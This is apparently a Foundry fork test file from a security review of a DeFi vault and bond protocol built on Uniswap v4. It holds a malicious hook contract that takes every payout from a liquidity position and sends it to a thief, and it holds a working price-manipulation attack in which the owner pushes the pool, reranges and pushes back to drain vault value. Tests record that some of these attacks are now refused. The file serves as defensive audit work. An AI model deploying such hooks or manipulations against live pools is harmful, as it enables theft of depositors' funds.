// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {Test, console2} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ReactorsForkTest, IStateView} from "./Reactors.t.sol";
import {Pusher, IPoolManagerLite} from "../fork/ReactorAttacks.t.sol";
import {ReactorVault} from "../../src/ReactorVault.sol";
import {IPositionManager, ReactorBonds, PoolPrice} from "../../src/ReactorBonds.sol";

interface IPM4 {
    struct Key {
        address c0;
        address c1;
        uint24 fee;
        int24 ts;
        address hooks;
    }

    function initialize(Key memory key, uint160 sqrtPriceX96) external returns (int24);
    function take(address currency, address to, uint256 amount) external;
}

interface IPosmFull {
    function modifyLiquidities(bytes calldata, uint256) external payable;
    function nextTokenId() external view returns (uint256);
    function transferFrom(address, address, uint256) external;
}

interface IPermit2Full {
    function approve(address token, address spender, uint160 amount, uint48 expiration) external;
}

/// Malicious v4 hook: afterRemoveLiquidity + afterRemoveLiquidityReturnsDelta. Takes everything a remove pays out.
contract StealHook {
    address constant PM = 0x8366a39CC670B4001A1121B8F6A443A643e40951;
    address immutable thief;

    constructor(address t) {
        thief = t;
    }

    function afterRemoveLiquidity(
        address,
        IPM4.Key calldata key,
        ModParams calldata,
        int256 delta,
        int256,
        bytes calldata
    ) external returns (bytes4, int256) {
        int128 a0 = int128(delta >> 128);
        int128 a1 = int128(delta);
        if (a0 > 0) IPM4(PM).take(key.c0, thief, uint128(a0));
        if (a1 > 0) IPM4(PM).take(key.c1, thief, uint128(a1));
        return (this.afterRemoveLiquidity.selector, delta);
    }

    struct ModParams {
        int24 tickLower;
        int24 tickUpper;
        int256 liquidityDelta;
        bytes32 salt;
    }
}

contract PoolPriceHarness {
    function usdgPerStock(uint160 s, bool stockIs0) external pure returns (uint256) {
        return PoolPrice.usdgPerStock(s, stockIs0);
    }
}


contract ReactorAttacks2Fork is ReactorsForkTest {
    address constant HOOK_ADDR = address((uint160(0xbeef) << 144) | uint160(0x0101)); // AFTER_REMOVE | RETURNS_DELTA
    // OKLO at $100: price1/0 = 1e18 / 100e6 = 1e10 -> sqrtP = 1e5 * 2^96
    uint160 constant OKLO_SQRT = uint160(100_000 * (uint256(1) << 96));

    function _mintTo(IPM4.Key memory k, int24 tl, int24 tu, uint128 liq, address to) internal returns (uint256 id) {
        id = IPosmFull(POSM).nextTokenId();
        bytes[] memory params = new bytes[](2);
        params[0] = abi.encode(k, tl, tu, uint256(liq), type(uint128).max, type(uint128).max, to, bytes(""));
        params[1] = abi.encode(k.c0, k.c1);
        IPosmFull(POSM).modifyLiquidities(abi.encode(abi.encodePacked(uint8(0x02), uint8(0x0d)), params), block.timestamp);
    }

    function _ownerTokens() internal {
        vm.startPrank(POOL_MANAGER);
        IERC20(USDG).transfer(owner, 50_000e6);
        IERC20(OKLO).transfer(owner, 5e18);
        vm.stopPrank();
        vm.startPrank(owner);
        IERC20(USDG).approve(PERMIT2, type(uint256).max);
        IERC20(OKLO).approve(PERMIT2, type(uint256).max);
        IPermit2Full(PERMIT2).approve(USDG, POSM, type(uint160).max, type(uint48).max);
        IPermit2Full(PERMIT2).approve(OKLO, POSM, type(uint160).max, type(uint48).max);
        vm.stopPrank();
    }

    /// FINDING: setPosition accepts a position in a pool with an owner-controlled hook. The hook takes everything that
    /// later leaves the position (redeems, rerange), including liquidity bonders paid for.
    function test_Attack_HookedPoolRefused() public {
        _ownerTokens();
        StealHook impl = new StealHook(owner);
        vm.etch(HOOK_ADDR, address(impl).code);
        IPM4.Key memory k = IPM4.Key(USDG, OKLO, 3000, 60, HOOK_ADDR);
        IPM4(POOL_MANAGER).initialize(k, OKLO_SQRT);

        vm.startPrank(owner);
        uint256 id = _mintTo(k, 228_000, 232_800, 1e13, address(rv)); // owner seeds a tiny position
        vm.expectRevert(ReactorVault.BadReactor.selector); // fixed 9 Dec: pools with a hook are refused
        rv.setPosition(1, id, OKLO);
        vm.stopPrank();
    }

    /// FINDING: a reactor whose position has zero liquidity bricks redeem (v4 refuses a 0-liquidity poke on an empty
    /// position: CannotUpdateEmptyPosition), and bonds to it.
    function test_Attack_EmptyPositionRefused() public {
        _ownerTokens();
        IPM4.Key memory k = IPM4.Key(USDG, OKLO, 3000, 60, address(0));
        IPM4(POOL_MANAGER).initialize(k, OKLO_SQRT);
        vm.startPrank(owner);
        uint256 id = _mintTo(k, 228_000, 232_800, 1e13, owner);
        bytes[] memory params = new bytes[](2);
        params[0] = abi.encode(id, uint256(1e13), uint128(0), uint128(0), bytes(""));
        params[1] = abi.encode(USDG, OKLO, owner);
        IPosmFull(POSM).modifyLiquidities(abi.encode(abi.encodePacked(uint8(0x01), uint8(0x11)), params), block.timestamp);
        IPosmFull(POSM).transferFrom(owner, address(rv), id);
        vm.expectRevert(ReactorVault.BadSetting.selector); // fixed 9 Dec: empty positions are refused
        rv.setPosition(1, id, OKLO);
        vm.stopPrank();
    }

    /// FINDING: the owner (or anyone the owner colludes with) moves the pool, reranges into a narrow range at the moved
    /// price inside a window it chose itself, and moves the pool back through the new range. No swap in rerange, no
    /// router: still an extraction of vault value.
    function test_Open_OwnerExtractsViaPushRerangePushBack() public {
        _ownerTokens();
        Pusher p = new Pusher(); // deployed by this test: pays from / to address(this)
        vm.startPrank(POOL_MANAGER);
        IERC20(USDG).transfer(address(this), 50_000e6);
        IERC20(USDG).transfer(alice, 20_000e6);
        IERC20(NNE).transfer(alice, 250e18);
        IERC20(NNE).transfer(address(this), 300e18);
        vm.stopPrank();
        IERC20(USDG).approve(address(p), type(uint256).max);
        IERC20(NNE).approve(address(p), type(uint256).max);
        // the vault grows through bonds (what it is for): ~50x today's position
        vm.prank(owner);
        bonds.setLimits(1_000_000e18, 1_000_000e6);
        vm.prank(keeper);
        bonds.setPrices(0.01e18, nnePrice, 1e6, 1e6, 1e6);
        vm.prank(alice);
        bonds.bondWithLiquidity(0, 250e18, 20_000e6, posLiquidity * 50, 0, block.timestamp);
        uint256 wf0 = IERC20(USDG).balanceOf(WELFARE_FUND) + IERC20(NNE).balanceOf(WELFARE_FUND) * nnePrice / 1e18;

        (uint160 s0, int24 t0,,) = IStateView(STATE_VIEW).getSlot0(NNE_POOL_ID);
        uint256 val0 = _vaultValueAt(nnePrice);
        uint256 me0 = IERC20(USDG).balanceOf(address(this)) + IERC20(NNE).balanceOf(address(this)) * nnePrice / 1e18;

        // 1. push NNE up ~30% (USDG in, NNE out => sqrtP down)
        uint160 target = uint160(uint256(s0) * vm.envOr("PUSH", uint256(816)) / 1000); // 816 = 1/sqrt(1.5): NNE +50%
        p.push(true, target);
        (uint160 s1, int24 t1,,) = IStateView(STATE_VIEW).getSlot0(NNE_POOL_ID);

        // 2. rerange into [t1, t0] at the pushed price: window = the pushed price itself
        int24 tl = (t1 / 100) * 100;
        int24 tu = ((t0 / 100) + 1) * 100;
        uint128 liq = _maxLiq(tl, tu, s1);
        vm.prank(owner);
        rv.rerange(0, tl, tu, liq, s1, s1, block.timestamp);

        // 3. push back to the original price through the new narrow range
        p.push(false, s0);

        uint256 val1 = _vaultValueAt(nnePrice);
        uint256 me1 = IERC20(USDG).balanceOf(address(this)) + IERC20(NNE).balanceOf(address(this)) * nnePrice / 1e18;
        console2.log("vault value before (USDG)", val0);
        console2.log("vault value after  (USDG)", val1);
        console2.log("attacker P&L (USDG, signed +)", me1 > me0 ? me1 - me0 : 0);
        console2.log("attacker loss (USDG)", me0 > me1 ? me0 - me1 : 0);
        uint256 wf1 = IERC20(USDG).balanceOf(WELFARE_FUND) + IERC20(NNE).balanceOf(WELFARE_FUND) * nnePrice / 1e18;
        vm.prank(owner);
        rv.collectFees(0);
        wf1 = IERC20(USDG).balanceOf(WELFARE_FUND) + IERC20(NNE).balanceOf(WELFARE_FUND) * nnePrice / 1e18;
        console2.log("welfare fund fees gained (USDG)", wf1 - wf0);
        assertLt(val1, val0 * 95 / 100, "vault lost >5%");
        assertGt(me1, me0, "attacker profits");
    }

    function _maxLiq(int24 tl, int24 tu, uint160 s) internal returns (uint128 best) {
        uint128 lo = 1;
        uint128 hi = 1e30;
        for (uint256 i; i < 110 && lo < hi; i++) {
            uint128 mid = lo + (hi - lo + 1) / 2;
            uint256 snap = vm.snapshotState();
            vm.prank(owner);
            (bool ok,) = address(rv).call(
                abi.encodeCall(ReactorVault.rerange, (0, tl, tu, mid, s, s, block.timestamp))
            );
            vm.revertToState(snap);
            if (ok) lo = mid;
            else hi = mid - 1;
        }
        best = lo;
    }

    /// Value of everything the vault holds (positions taken out) at a USDG-per-NNE price; state is restored.
    function _vaultValueAt(uint256 px) internal returns (uint256 v) {
        uint256 snap = vm.snapshotState();
        (uint160 s,,,) = IStateView(STATE_VIEW).getSlot0(NNE_POOL_ID);
        vm.prank(owner);
        rv.rerange(0, 238_300, 262_200, 1, s, s, block.timestamp);
        v = IERC20(USDG).balanceOf(address(rv)) + IERC20(NNE).balanceOf(address(rv)) * px / 1e18;
        vm.revertToState(snap);
    }

    /// How much USDG a zap can swap in the live reactor pool before the 2% pool check refuses the bond.
    function test_Open_ZapHeadroomInThinPool() public {
        Pusher p = new Pusher();
        vm.prank(POOL_MANAGER);
        IERC20(USDG).transfer(address(this), 50_000e6);
        IERC20(USDG).approve(address(p), type(uint256).max);
        (uint160 s0,,,) = IStateView(STATE_VIEW).getSlot0(NNE_POOL_ID);
        uint256 u0 = IERC20(USDG).balanceOf(address(this));
        p.push(true, uint160(uint256(s0) * 990_100 / 1_000_000)); // NNE +2% (sqrt 1/1.0202)
        console2.log("USDG to move NNE/USDG pool +2%", u0 - IERC20(USDG).balanceOf(address(this)));
        console2.log("pool price now / keeper", bonds.poolPrice(0), nnePrice);
    }
}

contract ReactorPriceUnit is Test {
    PoolPriceHarness h = new PoolPriceHarness();

    /// usdgPerStock checked independently for both currency orders (stock 18 dp, USDG 6 dp).
    function test_PriceConversionBothOrders() public view {
        uint256 Q96 = uint256(1) << 96;
        // stock is currency0 at $100: price1/0 = 100e6 / 1e18 = 1e-10 -> sqrtP = 2^96 / 1e5
        assertApproxEqRel(h.usdgPerStock(uint160(Q96 / 1e5), true), 100e6, 1e12);
        // stock is currency1 at $100: price1/0 = 1e18 / 100e6 = 1e10 -> sqrtP = 2^96 * 1e5
        assertApproxEqRel(h.usdgPerStock(uint160(Q96 * 1e5), false), 100e6, 1e12);
        // $0.01 stock, currency0: price1/0 = 1e4/1e18 = 1e-14 -> sqrtP = 2^96 / 1e7
        assertApproxEqAbs(h.usdgPerStock(uint160(Q96 / 1e7), true), 1e4, 1);
        // $10,000 stock, currency1: price1/0 = 1e18/1e10 = 1e8 -> sqrtP = 2^96 * 1e4
        assertApproxEqRel(h.usdgPerStock(uint160(Q96 * 1e4), false), 10_000e6, 1e12);
    }
}
